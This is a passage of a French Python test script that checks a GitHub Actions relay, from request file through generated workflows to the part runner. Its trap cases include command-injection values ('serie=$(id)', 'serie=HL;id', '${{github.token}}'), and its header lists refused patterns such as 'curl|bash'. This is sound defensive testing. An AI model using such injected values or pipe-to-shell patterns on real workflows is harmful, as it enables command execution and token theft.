#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""EPREUVES_DU_RELAIS_DES_SERIES — Dim 08-11-2026 (Paris). Simulation uniquement.

LE SENS EN TÊTE. Une seule propriété : CE QUE LIT LE JOUEUR = CE QUE DIT LA DEMANDE (et la table des séries pour ce
que la demande ne dit pas). Le lot 262 a été arrêté (relevé du Chat n°298, 07-11-2026) parce qu'à chaque tour un
relecteur neuf trouvait un nouvel endroit où deux réglages s'intervertissaient sans qu'aucune épreuve ne rougisse
(D-10, N-1, J1/J2, NV-1, NV-2). Cette épreuve suit donc chaque valeur d'une demande à travers TOUS les passages, tels
que le fabricant les écrit, jusqu'à la fonction de lecture du joueur lui-même ; ses sabotages intervertissent deux
valeurs à chaque passage, et chacun doit la faire rougir.

① RÔLE — Éprouver, au dépôt, la chaîne « fichier de demande → relais demande_de_serie.yml → bouton du circuit des
  séries → pas « Fabriquer la matrice » → pas « Jouer la part » et « Rassembler » → lecture des arguments par
  tests/outils/jouer_une_part.py et tests/outils/rassembler_les_parts.py », et le filet du fabricant pour le relais
  (méthode du bloc 2 du 08-11-2026, actions 3 à 5 ; choix n°347 : Q1 = 1, Q2 = 1, Q3 = 1, Q5 = 1).
② CONTEXTE D'APPEL — Chaque nuit par la certification (épreuve de tests/ qui accepte --saboter) ; à la main avant
  toute livraison qui touche le fabricant du circuit public, la table des séries, le joueur ou le rassembleur des
  parts (R-731) : python3 tests/EPREUVES_DU_RELAIS_DES_SERIES_Dim_08-11-2026.py <racine> [--saboter]
③ ENTRÉE — La racine d'un dépôt : on y prend programmes/FABRIQUER_LE_CIRCUIT_PUBLIC.py (ses gabarits RELAIS et SERIES,
  son filet), tests/LANCEMENT_DES_EPREUVES.json (la table), tests/outils/jouer_une_part.py et
  tests/outils/rassembler_les_parts.py (leur `lire_les_arguments`).
④ CONDITIONS D'ENTRÉE — bash, git et jq installés (comme sur les machines de GitHub) ; aucun réseau.
⑤ SORTIE — Le code de sortie : 0 si chaque cas (T, V, P, L, F ci-dessous) donne la réponse attendue et, avec
  --saboter, si chaque sabotage en fait échouer au moins un ; 1 sinon ; 2 si un sabotage ne s'applique plus.
  [rend: 1]
⑥ TRAITEMENT — GitHub est imité ainsi : pour chaque demande, un vrai dépôt git (la branche publique), un commit qui
  porte la demande ; le script du pas « relayer » est EXTRAIT du relais fabriqué et joué par « bash -e -o pipefail »
  (le shell de « shell: bash ») avec l'environnement de son bloc « env: », dont chaque expression « ${{ … }} » est
  remplacée par la valeur du contexte imité (github.event.before, github.sha, github.ref_name…) ; « gh » est un faux
  qui note ses arguments et, à « run list », applique avec jq le filtre « --jq » reçu à une liste JSON de passages
  imités (tour 2, N1 de Cowork : chaque état non fini, in_progress, queued, waiting, pending ou requested, est vu ;
  depuis l'étape FILE-2, 20-11-2026, P27 n'est plus un refus : la demande part sur les places libres). Les arguments de « gh workflow run » deviennent les entrées du bouton, contrôlées comme
  GitHub le ferait contre les entrées DÉCLARÉES du circuit des séries fabriqué (inconnue, choix hors liste, nombre
  illisible : refus ; absente : valeur par défaut). Le pas « Fabriquer la matrice », extrait du même fichier fabriqué,
  est joué avec ces entrées sur une copie minimale de la version (la table, le joueur des parts, un fichier vide par
  épreuve de la table) ; sa sortie « matrice » donne, ligne par ligne, l'environnement du pas « Jouer la part », joué
  avec un faux « unshare » qui note la ligne de commande ; cette ligne est lue par `lire_les_arguments` DU JOUEUR
  (Q3 = 1) ; de même « series » → « Rassembler » → `lire_les_arguments` du rassembleur. L'attendu est calculé à
  part, depuis la demande et la table lue en JSON par cette épreuve.
  T0 (cas réel, R-732) : la table de la racine dit, pour HL et Yahoo, l'épreuve, les machines et le lot du circuit
  en service avant le 08-11-2026 (series_longues.yml publié : entrées parts_hl 18, lot_hl 6, parts_yahoo 2,
  lot_yahoo 21 ; motifs "HISTORIQUE_LONG" et "COURS_PROPRE_DE_YAHOO" du pas matrice) — le TÉMOIN ci-dessous.
  Depuis le 11-11-2026 (plan V7, bloc 2bis), T0 ne compare que les séries du témoin : la table en porte d'autres.
  V (demandes valides) : V1 la demande réelle prévue au premier passage (méthode §4, action 7 : Yahoo, 2 machines,
  lots de 21) sur main · V2 « toutes », quatre nombres tous différents entre eux et des valeurs de la table, sur une
  version en attente · V3 HL seul, sans nombre (valeurs de la table), avec une ligne vide, un commentaire et sans fin
  de ligne finale · V4 « a_blanc=oui » : rien n'est lancé, le journal dit les valeurs · V5 Yahoo, clés dans un autre
  ordre. Pour chaque V : un seul « gh workflow run », sur la branche, version = branche ; chaque part 0..n-1 lue une
  fois ; nb_parts, lot, épreuve et relevé lus par le joueur = l'attendu ; épreuve et relevé lus par le rassembleur =
  ceux des parts de la même série ; les séries jouées = celles demandées.
  P (demandes piégées, chacune refusée, SANS aucun « gh workflow run », et pour SA raison : un fragment du message) :
  accent, tabulation, retour chariot, DEL, octet nul, valeur trop longue, clé donnée deux fois (NV-2), clé
  « version » (Q2 : la version est le nom de la branche), « ; », « $( ) », « ${{ }} », série inconnue ou à la mauvaise
  casse, nombres 0, 100 et 07, clé « serie » absente, « a_blanc » faux, deux fichiers dans le commit, deux commits
  dans la poussée, un nom hors de demandes/SERIE_<date>.txt, un fichier modifié et non ajouté, une branche créée par
  la poussée, une branche qui n'est pas une version, plus de 1 000 octets.
  Q (le réservoir, étape FILE-2, 20-11-2026 ; décisions de Jean-Luc A-884 ②, A-888 et du 20-11-2026 à 20h52) : JAMAIS
  un refus pour un passage en cours ; la demande part avec « premiere_place » et « nombre_de_places », la première place
  étant celle que rend un ORACLE écrit ici (`attendu_premiere` : la fenêtre de places consécutives la moins chargée,
  la charge lue dans le titre « … places p+n » des passages non finis des trois circuits longs, un titre sans places
  ignoré), et, pour Q1 à Q6 et Q9, une valeur écrite à la main qui doit être celle de l'oracle. Q1 une autre demande
  sur 1+3 · Q2 un titre sans places · Q3 3+4 et 1+18 · Q4 une fenêtre qui tourne (16+5) · Q5 la certification (1+15)
  · Q6 deux circuits · Q8 les titres des trois circuits · Q9 un titre « 08+3 » ignoré (D-2 de Cowork : « 08 » lu en
  octal arrêtait le compte) · Q5bis le titre de la certification porte ses places · Q7 les trois fiches longues sont
  des fiches du réservoir · (10-12-2026, A-1380) Q11 la situation réelle de 19h09 (1+25 en cours, 24 jobs de plus →
  place 8), Q12 une fenêtre de 20 jobs (place 2 prise → place 3), Q13 36 jobs, sommes égales (→ 7, la première place
  libre). Le pas matrice des séries (V) doit écrire la place de chaque entrée. S19 remet le refus
  global, S74, S75, S78, S79, S80, S81, S82 faussent le choix ou sa transmission.
  E (l'examen à la demande, décision de Jean-Luc du 08-11-2026 à 18h06) : E0 le circuit de certification a un bouton
  sans entrée obligatoire · E1 « circuit=examen » sur main → un seul « gh workflow run certifier_la_version.yml --ref
  main », sans réglage, compte des passages pris sur ce circuit · E2 à blanc → rien · E3 depuis une version en attente,
  E4 avec un réglage de série, E6 circuit inconnu, E7 clé circuit absente → refusés ; E5 un examen en attente → lancé
  (étape FILE-2 : places 1+TRANCHES_DE_LA_NUIT, la file est celle du groupe de la certification). Les
  demandes des cas V et P reçoivent « circuit=series » en tête (`relayer`).
  L (lecture du joueur et du rassembleur) : L1 « --lot » donné deux fois → refusé (NV-2) · L2 « --lot » absent →
  refusé (plus de valeur cachée) · L3 « --depuis » deux fois au rassembleur → refusé.
  F (le filet du fabricant) : F0 il accepte les gabarits fabriqués · F1 relais + une ligne qui porte la clé · F2
  relais + « ${{ … }} » dans son script · F3 relais + un programme du dépôt lancé · F4 relais + « defaults: » · F5
  le gabarit des séries + « actions: write » · F6 le gabarit des séries + le motif tapé « HISTORIQUE_LONG » (NV-1) ·
  (tour 2, I-2) F7 relais + clonage du dépôt privé · F8 « run: » sans bloc · F9 un pas « run » sans « shell: bash » ·
  F10 « $GITHUB_ENV » · F11 une poussée · F12 un second job aux pas indentés de huit qui lance python3 et une
  expression (cas du relecteur, B1) · F13 la clé écrite par un échappement YAML · F14 « permissions » au niveau du
  job : chacun refusé — depuis le tour 3 (superviseur R-759, « ARRÊTER ET SIMPLIFIER »), tous pour la même raison :
  le relais n'est pas, octet pour octet, le texte fabriqué.
  A (tour 3) : les essais du superviseur (uses tiers, curl|bash, awk system, alias de git, gh api, gh extension
  install, checkout tiers et tar, self-hosted, core.pager, une espace ajoutée) → refusés par l'empreinte ; A0 le
  relais fabriqué accepté. R (tour 3) : `refus_des_circuits_publies` sur un clone public d'essai : R1 les circuits
  fabriqués → 0 refus ; R2 relais modifié, R3 autre circuit avec actions: write, R4 write-all, R5 entre guillemets,
  R6 copie exacte du relais sous un autre nom, R7 (tour 4) un circuit sans « permissions: », R8 (tour 4)
  « Actions: Write » → 1 refus chacun. Tour 3, sur la relecture de Cowork du tour 2 : V6
  une demande d'exactement 1 000 octets passe (C3) ; P29 un passage en attente derrière 30 passages finis est vu (le
  faux gh applique « --limit », C7) ; (A-811, 15-11-2026) V2 porte une pointe, V7 main avec une pointe : la pointe
  arrive telle quelle à l'entrée « pointe » du bouton ; P30 une version en attente sans pointe, P31 abrégée, P36 en
  majuscules, P33 de 41 caractères, P34 donnée deux fois, E8 un examen avec une pointe → refusés pour leur raison ;
  G1 à G4 les réglages du GABARIT du relais, que l'empreinte ne garde pas :
  déclencheur push sur demandes/ seul (N5), ubuntu-latest (N5), fetch-depth 2 et persist-credentials false (N7), gh
  employé seulement pour « run list » et « workflow run », un seul job (N6).
  V0 (tour 2, I-1) : le bouton appuyé sans relais, seule la version donnée : les défauts DÉCLARÉS du bouton mènent
  le joueur aux valeurs de la table. P28 (tour 2, m-3) : une demande qui règle une série qu'elle ne joue pas. Le
  rassembleur : « --depuis » et « --travail » comparés aussi (tour 2, m-2).
⑦ UNITÉ — Des codes de sortie.
⑧ POURQUOI — Méthode du bloc 2, action 5 (« UNE épreuve qui suit chaque valeur de la demande jusqu'au joueur ») ;
  décision n°309 ; le lot 262 arrêté (n°298). Une épreuve qui reste verte quand on retire ce qu'elle teste n'est pas
  une preuve : d'où un sabotage par passage, qui intervertit deux valeurs.
⑨ CE QUI CLOCHE — Rien n'est joué sur GitHub : le déclencheur « push », le filtre « paths », la permission
  « actions: write », le vrai « gh », la conversion par GitHub des entrées « number » et de la matrice JSON en texte
  sont IMITÉS (niveau 1 et 2 de la méthode, action 7). Le pas matrice tourne sous bash et non sous ETAPE_MUETTE.
  « LC_ALL=C » du relais n'est pas éprouvé seul : le contrôle ASCII le précède et refuse tout octet hors de l'ASCII
  (seule la locale « C.utf8 » existe sur la machine du Chat). La course entre deux relais (le premier lance, le
  passage n'est pas encore listé quand le second regarde) n'est pas éprouvée : THÉORIQUE.
⑩ EFFET — Écrit dans des dossiers jetables, effacés à la fin.
⑪ TERMINAISON — Rend la main ; chaque lancement est borné à 120 secondes ; sort par sys.exit.
  [sort: oui]
"""
import importlib.util
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile

_args = [a for a in sys.argv[1:] if not a.startswith("--")]
DEPOT = os.path.abspath(_args[0] if _args else ".")
FABRICANT = "programmes/FABRIQUER_LE_CIRCUIT_PUBLIC.py"
TABLE = "tests/LANCEMENT_DES_EPREUVES.json"
JOUEUR = "tests/outils/jouer_une_part.py"
RASSEMBLEUR = "tests/outils/rassembler_les_parts.py"
JOUEUR_D_EPREUVE = "tests/outils/jouer_une_epreuve_longue.py"   # 15-11-2026 (GHUB ②) : la matrice des épreuves longues
GIT_ENV = dict(os.environ, GIT_CONFIG_GLOBAL=os.devnull, GIT_CONFIG_NOSYSTEM="1", GIT_AUTHOR_NAME="essai",
               GIT_AUTHOR_EMAIL="essai@exemple.invalid", GIT_COMMITTER_NAME="essai",
               GIT_COMMITTER_EMAIL="essai@exemple.invalid")
# LE TÉMOIN (R-732, cas réel) : ce que le circuit en service jouait avant le 08-11-2026, lu ce jour-là dans
# .github/workflows/series_longues.yml du dépôt (entrées du bouton l.65-80, motifs du pas matrice l.228) et dans la
# table (clés de « series_hors_de_la_nuit »). Recopié VOLONTAIREMENT : c'est la référence fixe qui fait rougir une
# table où deux séries ont échangé leur épreuve ou leurs réglages (la table seule ne peut pas se contredire).
TEMOIN = {"HL": ("tests/EPREUVES_DE_L_HISTORIQUE_LONG_Dim_04-10-2026.py", 18, 6),
          "Yahoo": ("tests/EPREUVES_DU_COURS_PROPRE_DE_YAHOO_Jeu_22-10-2026.py", 2, 21)}
HORODATAGE = r"(?:Lun|Mar|Mer|Jeu|Ven|Sam|Dim)_[0-9]{2}-[0-9]{2}-[0-9]{4}_[0-9]{2}h[0-9]{2}"
NOM = "demandes/DEMANDE_2026-11-08_17h00.txt"
# Le faux gh (tour 2, relecture de Cowork du 08-11-2026, N1) : à « run list », il rend la LISTE JSON des passages
# imités (FAUX_GH_PASSAGES) passée par le filtre « --jq » qu'il a reçu, appliqué par jq, comme le vrai gh ; avant,
# il imprimait un compte tout fait et le filtre du relais n'était jamais éprouvé.
FAUX_GH = '''#!/usr/bin/env python3
import json, os, subprocess, sys
a = sys.argv[1:]
with open(os.environ["FAUX_GH_JOURNAL"], "a", encoding="utf-8") as f:
    f.write(json.dumps({"args": a, "repo": os.environ.get("GH_REPO"), "jeton": os.environ.get("GH_TOKEN")}) + "\\n")
if a[:2] == ["run", "list"]:
    # étape FILE-2 (20-11-2026) : le relais lit l'état et le titre (qui porte les places) de chaque passage
    if "--jq" not in a or "--json" not in a or a[a.index("--json") + 1] != "status,displayTitle":
        sys.exit("faux gh : run list sans --json status,displayTitle ou sans --jq")
    passages = json.loads(os.environ.get("FAUX_GH_PASSAGES", "[]"))
    if isinstance(passages, dict):   # 15-11-2026 (GHUB ②) : des passages propres à chaque circuit
        passages = passages.get(a[a.index("--workflow") + 1], []) if "--workflow" in a else []
    if "--limit" in a:
        passages = passages[:int(a[a.index("--limit") + 1])]   # le plus récent d'abord, comme gh
    p = subprocess.run(["jq", "-r", a[a.index("--jq") + 1]], input=json.dumps(passages),
                       capture_output=True, text=True)
    sys.stdout.write(p.stdout)
    sys.exit(p.returncode)
'''
FAUX_UNSHARE = '''#!/usr/bin/env python3
import json, os, sys
with open(os.environ["FAUX_UNSHARE_JOURNAL"], "a", encoding="utf-8") as f:
    f.write(json.dumps(sys.argv[1:]) + "\\n")
sys.exit(int(os.environ.get("FAUX_UNSHARE_CODE", "0")))
'''

# Les demandes : (nom, branche, texte, attendu) ; attendu = None (acceptée) ou le fragment du message de refus.
# Les cas de forme de la poussée (deux fichiers, deux commits…) sont traités à part dans `tour`.
VALIDES = [
    ("V1 la demande réelle du premier passage", "main", "serie=Yahoo\nparts_yahoo=2\nlot_yahoo=21\n"),
    ("V2 toutes, quatre nombres distincts", "travail-essai",
     "serie=toutes\npointe=1c5302a94959b9702e41bb49b13c7a5220a6da43\nparts_hl=3\nlot_hl=13\nparts_yahoo=4\n"
     "lot_yahoo=11\n"),
    # V7 (A-811, 15-11-2026) : main avec sa pointe — la pointe vraie d'une version en attente le 15-11-2026 (QE2)
    ("V7 main avec une pointe", "main", "serie=HL\npointe=1c5302a94959b9702e41bb49b13c7a5220a6da43\n"),
    ("V3 HL seul, valeurs de la table", "main", "# premier essai\n\nserie=HL"),
    ("V4 a blanc", "main", "serie=toutes\nparts_hl=5\nlot_hl=9\na_blanc=oui\n"),
    ("V5 clés dans un autre ordre", "main", "lot_yahoo=7\nparts_yahoo=5\nserie=Yahoo\n"),
]
PIEGEES = [
    ("P01 accent", "serie=Yahoo\nlot_yahoo=7é\n", "ASCII"),
    ("P02 tabulation", "serie=Yahoo\nlot_yahoo=\t7\n", "ASCII"),
    ("P03 retour chariot", "serie=Yahoo\r\nlot_yahoo=7\r\n", "ASCII"),
    ("P04 DEL", "serie=Yahoo\x7f\n", "ASCII"),
    ("P05 octet nul", "serie=Yahoo\x00\n", "ASCII"),
    ("P06 valeur de 21 caractères", "serie=" + "A" * 21 + "\n", "illisible"),
    ("P07 clé donnée deux fois (NV-2)", "serie=HL\nlot_hl=13\nlot_hl=11\n", "deux fois"),
    ("P08 clé version (Q2)", "serie=HL\nversion=main\n", "inconnue"),
    ("P09 point-virgule", "serie=HL;id\n", "illisible"),
    ("P10 substitution", "serie=$(id)\n", "illisible"),
    ("P11 expression de GitHub", "serie=${{github.token}}\n", "illisible"),
    ("P12 série à la mauvaise casse", "serie=hl\n", "serie inconnue"),
    ("P13 série inconnue", "serie=lesdeux\n", "serie inconnue"),
    ("P14 nombre 0", "serie=HL\nparts_hl=0\n", "1 a 99"),
    ("P15 nombre 100", "serie=HL\nlot_hl=100\n", "1 a 99"),
    ("P16 nombre 07", "serie=Yahoo\nparts_yahoo=07\n", "1 a 99"),
    ("P17 clé serie absente", "parts_hl=3\n", "manque"),
    ("P18 a_blanc faux", "serie=HL\na_blanc=peut\n", "a_blanc"),
    ("P19 plus de 1000 octets", "serie=HL\n" + "#" * 79 + "\n" * 1 + ("#" * 79 + "\n") * 12, "octets"),
    ("P20 espace autour du signe égal", "serie = HL\n", "illisible"),
    ("P28 elle règle une série qu'elle ne joue pas (m-3)", "serie=HL\nparts_yahoo=5\n", "qu'elle ne joue pas"),
    # A-811 (15-11-2026) : la pointe a SON motif, 40 caractères hexadécimaux en minuscules, et ne vient qu'une fois
    ("P31 pointe abrégée", "serie=HL\npointe=1c5302a9\n", "pointe de 40"),
    ("P36 pointe en majuscules", "serie=HL\npointe=1C5302A94959B9702E41BB49B13C7A5220A6DA43\n", "pointe de 40"),
    ("P33 pointe de 41 caractères", "serie=HL\npointe=1c5302a94959b9702e41bb49b13c7a5220a6da431\n", "pointe de 40"),
    ("P34 pointe donnée deux fois", "serie=HL\npointe=1c5302a94959b9702e41bb49b13c7a5220a6da43\n"
     "pointe=1c5302a94959b9702e41bb49b13c7a5220a6da43\n", "deux fois"),
]


def lancer(args, env=None, cwd=None, entree=None):
    """Lance une commande ; rend (code, sortie et erreur réunies).

    ① RÔLE — Un lancement borné. ② CONTEXTE D'APPEL — Partout. ③ ENTRÉE — `args`, `env` (GIT_ENV par défaut), `cwd`,
    `entree` (texte envoyé sur l'entrée). ④ CONDITIONS D'ENTRÉE — —
    ⑤ SORTIE — DEUX valeurs : le code, le texte. [rend: 2]
    ⑥ TRAITEMENT — subprocess.run, borné à 120 s. ⑦ UNITÉ — — ⑧ POURQUOI — —
    ⑨ CE QUI CLOCHE — Un dépassement lève TimeoutExpired : l'épreuve sort sur une trace, code non nul.
    ⑩ EFFET — Ce que fait la commande. ⑪ TERMINAISON — Rend la main ; 120 s au plus. [sort: non]
    """
    p = subprocess.run(args, capture_output=True, text=True, env=env or GIT_ENV, cwd=cwd, timeout=120, input=entree,
                       errors="replace")
    return p.returncode, p.stdout + p.stderr


def charger(chemin, nom):
    """Charge un programme comme un module.

    ① RÔLE — Appeler les fonctions de la racine éprouvée. ② CONTEXTE D'APPEL — `tour`. ③ ENTRÉE — `chemin`, `nom`.
    ④ CONDITIONS D'ENTRÉE — — ⑤ SORTIE — UNE valeur : le module. [rend: 1] ⑥ TRAITEMENT — importlib ; le dossier du
    programme est mis en tête de sys.path le temps de l'import (le rassembleur importe jouer_une_part par son nom).
    ⑦ UNITÉ — — ⑧ POURQUOI — Q3 = 1 : lire avec la fonction du joueur lui-même.
    ⑨ CE QUI CLOCHE — Le code de tête du programme s'exécute (le fabricant lit la table à l'import) ; un module
    « jouer_une_part » déjà importé d'une autre racine serait repris : il est retiré de sys.modules avant.
    ⑩ EFFET — — ⑪ TERMINAISON — Rend la main, ou lève. [sort: non]
    """
    sys.modules.pop("jouer_une_part", None)
    sys.path.insert(0, os.path.dirname(chemin))
    try:
        spec = importlib.util.spec_from_file_location(nom, chemin)
        module = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(module)
    finally:
        sys.path.pop(0)
    return module


def pas_du_gabarit(texte, ident):
    """Rend (environnement brut, script) du premier pas d'identifiant `ident` d'un circuit fabriqué.

    ① RÔLE — Jouer le pas tel que le circuit le porte, sans le recopier.
    ② CONTEXTE D'APPEL — `tour`, pour « relayer », « matrice », « jouer_la_part », « rassembler ».
    ③ ENTRÉE — `texte` : le fichier de circuit ; `ident` : la valeur de « id: ».
    ④ CONDITIONS D'ENTRÉE — Le pas porte « id: », puis éventuellement « env: », puis « run: | ».
    ⑤ SORTIE — DEUX valeurs : {nom : valeur écrite} du bloc « env: » du pas, et le script (sans son indentation) ;
      (None, "") si le pas manque. [rend: 2]
    ⑥ TRAITEMENT — lecture par indentation : la ligne « id: <ident> », le bloc « env: » à la même marge, ses lignes
      « NOM: valeur » plus indentées, puis « run: | » et les lignes plus indentées que lui.
    ⑦ UNITÉ — — ⑧ POURQUOI — Fiche en tête.
    ⑨ CE QUI CLOCHE — Pas un lecteur YAML ; une valeur d'environnement entre guillemets garde ses guillemets.
    ⑩ EFFET — — ⑪ TERMINAISON — Rend la main. [sort: non]
    """
    lignes = texte.split("\n")
    debut = [i for i, l in enumerate(lignes) if l.strip() == "id: " + ident]
    if not debut:
        return None, ""
    i = debut[0]
    marge = len(lignes[i]) - len(lignes[i].lstrip())
    env = {}
    while i < len(lignes) and lignes[i].strip() != "run: |":
        if lignes[i].strip() == "env:" and len(lignes[i]) - len(lignes[i].lstrip()) == marge:
            k = i + 1
            while k < len(lignes) and len(lignes[k]) - len(lignes[k].lstrip()) > marge:
                nom, _, valeur = lignes[k].strip().partition(": ")
                env[nom] = valeur
                k += 1
            i = k
            continue
        i += 1
    if i == len(lignes):
        return None, ""
    corps = []
    for l in lignes[i + 1:]:
        if l.strip() and len(l) - len(l.lstrip()) <= marge:
            break
        corps.append(l[marge + 2:])
    return env, "\n".join(corps) + "\n"


def resoudre(env, contexte):
    """Remplace chaque valeur « ${{ expression }} » d'un bloc « env: » par sa valeur dans le contexte imité.

    ① RÔLE — Imiter GitHub, qui remplace les expressions d'un bloc « env: » avant de lancer le pas.
    ② CONTEXTE D'APPEL — `tour`, avant chaque pas joué.
    ③ ENTRÉE — `env` : {nom : valeur écrite} ; `contexte` : {expression : valeur}.
    ④ CONDITIONS D'ENTRÉE — —
    ⑤ SORTIE — UNE valeur : {nom : texte}. Lève KeyError pour une expression absente du contexte. [rend: 1]
    ⑥ TRAITEMENT — une valeur qui est exactement « ${{ x }} » prend contexte[x], convertie en texte comme GitHub (un
      entier « 3 », un texte tel quel) ; une autre valeur reste telle quelle.
    ⑦ UNITÉ — — ⑧ POURQUOI — Un sabotage qui branche une variable sur une autre expression doit changer la valeur lue.
    ⑨ CE QUI CLOCHE — Une expression composée (« a || b ») n'est pas évaluée : elle lève KeyError.
    ⑩ EFFET — — ⑪ TERMINAISON — Rend la main, ou lève. [sort: non]
    """
    sortie = {}
    for nom, valeur in env.items():
        m = re.fullmatch(r"\$\{\{ ([^}]+) \}\}", valeur)
        sortie[nom] = str(contexte[m.group(1)]) if m else valeur
    return sortie


def entrees_declarees(series):
    """Rend {nom : (type, options, défaut, obligatoire)} des entrées « workflow_dispatch » du circuit des séries.

    ① RÔLE — Imiter le contrôle que GitHub fait des entrées données à « gh workflow run ».
    ② CONTEXTE D'APPEL — `tour`, une fois.
    ③ ENTRÉE — `series` : le texte du circuit des séries fabriqué.
    ④ CONDITIONS D'ENTRÉE — Le bloc « inputs: » à quatre espaces, chaque entrée à six, ses clés à huit.
    ⑤ SORTIE — UNE valeur : le dictionnaire. [rend: 1]
    ⑥ TRAITEMENT — lecture par indentation ; « options » lu en JSON ; « default » sans ses guillemets.
    ⑦ UNITÉ — — ⑧ POURQUOI — Une entrée envoyée mais non déclarée est refusée par GitHub ; une entrée déclarée et non
      envoyée prend son défaut : l'attendu dépend des deux.
    ⑨ CE QUI CLOCHE — Pas un lecteur YAML.
    ⑩ EFFET — — ⑪ TERMINAISON — Rend la main. [sort: non]
    """
    lignes = series.split("\n")
    i = lignes.index("    inputs:") + 1
    entrees, nom = {}, None
    while i < len(lignes) and (lignes[i].startswith("      ") or not lignes[i].strip()):
        l = lignes[i]
        m = re.match(r"^      ([a-z_]+):$", l)
        if m:
            nom = m.group(1)
            entrees[nom] = {"type": "string", "options": None, "default": None, "required": False}
        m = re.match(r"^        (type|options|default|required): (.*)$", l)
        if m and nom:
            cle, v = m.groups()
            entrees[nom][cle] = (json.loads(v) if cle == "options" else v.strip('"') if cle == "default" else
                                 v == "true" if cle == "required" else v)
        i += 1
    return entrees


def tour(racine):
    """Joue tous les cas sur une racine ; rend la liste des cas faux (vide : tout est conforme).

    ① RÔLE — Le corps de l'épreuve (fiche en tête, ⑥).
    ② CONTEXTE D'APPEL — `main`, une fois sur la racine, puis une fois par copie sabotée.
    ③ ENTRÉE — `racine`.
    ④ CONDITIONS D'ENTRÉE — Fiche en tête, ④.
    ⑤ SORTIE — UNE valeur : la liste des cas faux, chacun avec ce qui a été lu. [rend: 1]
    ⑥ TRAITEMENT — Fiche en tête, ⑥.
    ⑦ UNITÉ — — ⑧ POURQUOI — Fiche en tête.
    ⑨ CE QUI CLOCHE — Une erreur imprévue d'un cas (pas extrait absent, expression inconnue…) est rangée parmi les
      cas faux avec son message : elle ne fait jamais passer l'épreuve.
    ⑩ EFFET — Écrit dans un dossier jetable, effacé à la fin.
    ⑪ TERMINAISON — Rend la main. [sort: non]
    """
    faux = []
    d = tempfile.mkdtemp(prefix="relais_series_")
    try:
        try:
            F = charger(os.path.join(racine, FABRICANT), "FABRICANT_EPROUVE")
            J = charger(os.path.join(racine, JOUEUR), "JOUEUR_DES_PARTS_EPROUVE")
            R = charger(os.path.join(racine, RASSEMBLEUR), "RASSEMBLEUR_EPROUVE")
        except Exception as e:   # noqa: BLE001 — tout échec de chargement est un cas faux
            return [f"chargement : {type(e).__name__} : {e}"]
        if F.RELAIS is None or F.SERIES is None:
            return [f"le fabricant n'a pas fabriqué ses gabarits : {F.ERREUR_DE_LA_TABLE}"]
        # les trois circuits du réservoir, dans l'ordre où le relais doit lire leurs passages (étape FILE-2, 20-11-2026) ;
        # écrits ici à partir des chemins, et non lus dans CIRCUITS_DU_GROUPE_LONG, pour que S49 morde
        LONGS = [os.path.basename(F.CIRCUIT_SERIES), os.path.basename(F.CIRCUIT_EPREUVES),
                 os.path.basename(F.CIRCUIT_CERTIFICATION)]
        table = json.load(open(os.path.join(racine, TABLE), encoding="utf-8"))
        # l'attendu : la table lue ICI, en JSON, sans le fabricant
        ref = {}
        for epreuve, e in table["series_hors_de_la_nuit"].items():
            s = e.get("serie_du_circuit")
            if isinstance(s, dict):
                ref[s.get("code")] = (epreuve, s.get("machines"), s.get("lot"), e.get("releve"))
        # T0 : le cas réel — HL et Yahoo seulement : la table peut porter d'autres séries (bloc 2bis du plan V7,
        # 11-11-2026, agent E : séries Boucle et Signaux ajoutées), le témoin ne dit que ce que jouait le circuit
        # en service avant le 08-11-2026 ; une série du témoin disparue de la table reste un écart
        if {c: v[:3] for c, v in ref.items() if c in TEMOIN} != TEMOIN:
            faux.append(f"T0 la table ne dit plus ce que jouait le circuit en service : {ref}")
        entrees = entrees_declarees(F.SERIES)
        outils = os.path.join(d, "outils")
        os.makedirs(outils)
        for nom, texte in (("gh", FAUX_GH), ("unshare", FAUX_UNSHARE)):
            open(os.path.join(outils, nom), "w").write(texte)
            os.chmod(os.path.join(outils, nom), 0o755)
        version = os.path.join(d, "version")   # la copie minimale de la version jouée par le pas matrice
        os.makedirs(os.path.join(version, "tests", "outils"))
        shutil.copyfile(os.path.join(racine, TABLE), os.path.join(version, TABLE))
        shutil.copyfile(os.path.join(racine, JOUEUR), os.path.join(version, JOUEUR))
        for epreuve in table["series_hors_de_la_nuit"]:
            open(os.path.join(version, epreuve), "w").close()
        # 15-11-2026 (GHUB ②) : le pas matrice des épreuves longues lance tests/outils/jouer_une_epreuve_longue.py, qui
        # lit la table par le fabricant de la version ; chaque épreuve longue y est un fichier vide
        os.makedirs(os.path.join(version, "programmes"))
        shutil.copyfile(os.path.join(racine, FABRICANT), os.path.join(version, FABRICANT))
        shutil.copyfile(os.path.join(racine, JOUEUR_D_EPREUVE), os.path.join(version, JOUEUR_D_EPREUVE))
        for e in (table.get("epreuves_longues") or {}).values():
            open(os.path.join(version, e["chemin"]), "a").close()
        env_relais, script_relais = pas_du_gabarit(F.RELAIS, "relayer")
        env_matrice, script_matrice = pas_du_gabarit(F.SERIES, "matrice")
        env_jouer, script_jouer = pas_du_gabarit(F.SERIES, "jouer_la_part")
        env_rass, script_rass = pas_du_gabarit(F.SERIES, "rassembler")
        if None in (env_relais, env_matrice, env_jouer, env_rass):
            return faux + ["un pas du relais ou du circuit des séries est introuvable (relayer, matrice, "
                           "jouer_la_part, rassembler)"]
        compteur = [0]

        def depot(branche, fichiers, autres_commits=0, nouvelle_branche=False, modifier=False):
            """Rend (avant, après, dossier) d'une poussée imitée : un dépôt, sa pointe d'avant, le commit poussé.

            ① RÔLE — Fabriquer la branche publique et la poussée que le relais reçoit.
            ② CONTEXTE D'APPEL — `relayer`, une fois par cas.
            ③ ENTRÉE — `branche` ; `fichiers` : [(chemin, octets)] du commit poussé ; `autres_commits` : commits de code avant lui ; `nouvelle_branche` : pointe d'avant nulle ; `modifier` : la demande existe déjà à la base.
            ④ CONDITIONS D'ENTRÉE — —
            ⑤ SORTIE — TROIS valeurs : pointe d'avant (40 zéros si nouvelle branche), commit poussé, dossier. [rend: 3]
            ⑥ TRAITEMENT — git init, un commit de base, les commits demandés.
            ⑦ UNITÉ — —
            ⑧ POURQUOI — Les gardes ① du relais (un seul commit, un seul fichier ajouté) se jugent sur un vrai historique git.
            ⑨ CE QUI CLOCHE — Un « git » qui échoue n'est pas signalé ici : le relais le verra (commit absent).
            ⑩ EFFET — Écrit dans le dossier jetable du tour.
            ⑪ TERMINAISON — Rend la main. [sort: non]
            """
            compteur[0] += 1
            r = os.path.join(d, f"public_{compteur[0]}")
